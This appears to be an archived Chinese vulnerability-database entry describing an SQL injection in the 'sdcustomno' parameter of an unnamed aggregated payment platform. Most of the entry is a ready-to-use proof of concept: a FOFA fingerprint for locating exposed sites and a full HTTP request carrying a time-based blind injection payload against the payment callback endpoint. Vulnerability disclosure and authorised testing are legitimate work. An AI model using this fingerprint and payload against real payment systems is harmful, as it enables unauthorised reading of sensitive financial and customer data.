---
title: 聚合支付平台接口sdcustomno存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 聚合支付平台
published: '2024-11-11'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8439.html
biupoc_url: https://poc.biu.life/ti/Jc_4UE6xocITm2nsVfAU55Zx0DINZK_GFCiMg2-vW29t7RhjPzJDNiswrD7PFjZ14w0QBa9EKNBqgKqvfTnZyn06kYZbDgzEJUjOiEdxuQ0fng
references: []
---

# 聚合支付平台接口sdcustomno存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Jc_4UE6xocITm2nsVfAU55Zx0DINZK_GFCiMg2-vW29t7RhjPzJDNiswrD7PFjZ14w0QBa9EKNBqgKqvfTnZyn06kYZbDgzEJUjOiEdxuQ0fng) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：聚合支付平台
- **收录日期**：2024-11-11
- **PoC 状态**：Public

## 描述

某第三方聚合支付平台sdcustomno接口存在SQL注入漏洞，该漏洞会产生攻击者可任意读取数据库敏感信息

## PoC

```http
# 聚合支付平台接口sdcustomno存在SQL注入漏洞



聚合支付平台接口sdcustomno存在SQL注入漏洞



## fofa



```javascript

"/Public/theme/view4/css/style.css"

```



## poc



```javascript

GET /pay_UPALIWAP_callbackurl?sdcustomno=*%27)%20AND%20(SELECT%202655%20FROM%20(SELECT(SLEEP(5)))DNPm)%20AND%20(%27RWpf%27=%27RWpf HTTP/1.1

Host: 127.0.0.1                                                                                          

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7

Accept-Encoding: gzip, deflate, br, zstd

Accept-Language: zh-CN,zh;q=0.9,ru;q=0.8,en;q=0.7

Cache-Control: max-age=0

Connection: keep-alive

```



![image-20241107115047722](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202411071150773.png)
```

独立文件：[`pocs/2024/2024_聚合支付平台接口sdcustomno存在sql注入漏洞.http`](../../pocs/2024/2024_聚合支付平台接口sdcustomno存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8439.html
- 无
